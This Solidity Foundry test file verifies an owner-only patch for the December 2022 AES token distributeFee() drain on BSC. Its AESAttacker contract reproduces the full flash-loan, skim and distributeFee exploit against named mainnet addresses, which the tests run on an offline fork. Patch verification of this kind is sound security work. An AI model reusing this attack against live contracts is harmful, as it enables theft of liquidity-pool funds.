// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the AES (AEST, BSC, Dec 2022) distributeFee() drain.
//
// The fix (patch/fix.diff): distributeFee() gets the contract's existing onlyOwner
// modifier, so an outsider can no longer trigger the 6 x swapFeeTotal payout out of the
// PancakeSwap pair's AES balance. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/AEST.sol) compiled with the on-chain contract's exact
// compiler settings (0.8.4, optimizer off); it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-AES_exp --match-path test/AES_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IAEST is IERC20Like {
    function distributeFee() external;
    function swapFeeTotal() external view returns (uint256);
    function owner() external view returns (address);
    function monkeyWallet() external view returns (address);
    function birdWallet() external view returns (address);
    function foundationWallet() external view returns (address);
    function technologyWallet() external view returns (address);
    function marketingWallet() external view returns (address);
}

interface IPair {
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDODO {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IAEST constant AES = IAEST(0xdDc0CFF76bcC0ee14c3e73aF630C029fe020F907);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IPair constant PAIR = IPair(0x40eD17221b3B2D8455F4F1a05CAc6b77c5f707e3);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A;

/// The DeFiHackLabs attack from test/AES_exp.sol (testExploit + DPPFlashLoanCall),
/// moved into its own contract so it can run against both versions.
contract AESAttacker {
    uint256 constant FLASH = 100_000 * 1e18;

    function run() external {
        USDT.approve(address(ROUTER), type(uint256).max);
        AES.approve(address(ROUTER), type(uint256).max);
        IDODO(DODO).flashLoan(0, FLASH, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        _swap(address(USDT), address(AES), FLASH);
        AES.transfer(address(PAIR), AES.balanceOf(address(this)) / 2);
        for (uint256 i = 0; i < 37; i++) {
            PAIR.skim(address(PAIR));
        }
        PAIR.skim(address(this));
        AES.distributeFee();
        PAIR.sync();
        _swap(address(AES), address(USDT), AES.balanceOf(address(this)));
        USDT.transfer(DODO, FLASH);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, address(this), block.timestamp);
    }
}

contract AESPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xddc0cff76bcc0ee14c3e73af630c029fe020f907.hex";
    // Ownable._owner: ERC20 uses slots 0-4 (_balances, _allowances, _totalSupply, _name, _symbol).
    bytes32 constant OWNER_SLOT = bytes32(uint256(5));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_695_904);
        vm.label(address(AES), "AEST");
        vm.label(address(PAIR), "AES/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(AES), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets anyone drain the pair's USDT.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        AESAttacker attacker = new AESAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        assertGt(profit, 60_000 ether, "vulnerable pair should be drained");
    }

    /// Same attack against the patched token: distributeFee() reverts, nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 pairAesBefore = AES.balanceOf(address(PAIR));
        (uint112 r0, uint112 r1,) = PAIR.getReserves();

        AESAttacker attacker = new AESAttacker();
        vm.expectRevert("Ownable: caller is not the owner");
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair AES after", AES.balanceOf(address(PAIR)), 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(AES.balanceOf(address(PAIR)), pairAesBefore, "pair keeps its AES");
        assertEq(r0After, r0, "USDT reserve unchanged");
        assertEq(r1After, r1, "AES reserve unchanged");
    }

    /// The token still works: a buy accrues swapFeeTotal, outsiders cannot pay it out,
    /// the owner can, with the original 2:1:1:1:1 split, and the accumulator resets.
    function test_patched_ownerDistributesFeeAndTradingWorks() public {
        _applyPatch();
        // The offline fork snapshot only holds the storage slots the original PoC touched;
        // the owner slot is not among them, so set a stand-in owner.
        address owner_ = makeAddr("aesOwner");
        vm.store(address(AES), OWNER_SLOT, bytes32(uint256(uint160(owner_))));
        assertEq(AES.owner(), owner_);

        // An honest user buys AES for 1,000 USDT; the fee-on-transfer path is untouched.
        address alice = makeAddr("alice");
        deal(address(USDT), alice, 1_000 ether);
        uint256 feeBefore = AES.swapFeeTotal();
        vm.startPrank(alice);
        USDT.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(AES);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1_000 ether, 0, path, alice, block.timestamp);
        vm.stopPrank();
        assertGt(AES.balanceOf(alice), 0, "buy delivers AES");
        uint256 fee = AES.swapFeeTotal();
        assertGt(fee, feeBefore, "buy accrues swapFeeTotal");
        emit log_named_decimal_uint("alice AES bought", AES.balanceOf(alice), 18);
        emit log_named_decimal_uint("swapFeeTotal", fee, 18);

        // Outsiders cannot trigger the payout.
        vm.prank(alice);
        vm.expectRevert("Ownable: caller is not the owner");
        AES.distributeFee();

        // The owner can: monkey gets 2x, the other four wallets 1x each, from the pair.
        address monkey = AES.monkeyWallet();
        address bird = AES.birdWallet();
        uint256 monkeyBefore = AES.balanceOf(monkey);
        uint256 birdBefore = AES.balanceOf(bird);
        uint256 pairBefore = AES.balanceOf(address(PAIR));
        vm.prank(owner_);
        AES.distributeFee();
        assertEq(AES.balanceOf(monkey), monkeyBefore + 2 * fee, "monkey wallet paid 2x");
        assertEq(AES.balanceOf(bird), birdBefore + fee, "bird wallet paid 1x");
        assertEq(pairBefore - AES.balanceOf(address(PAIR)), 6 * fee, "6x paid from the pair, as designed");
        assertEq(AES.swapFeeTotal(), 0, "accumulator reset");
    }
}
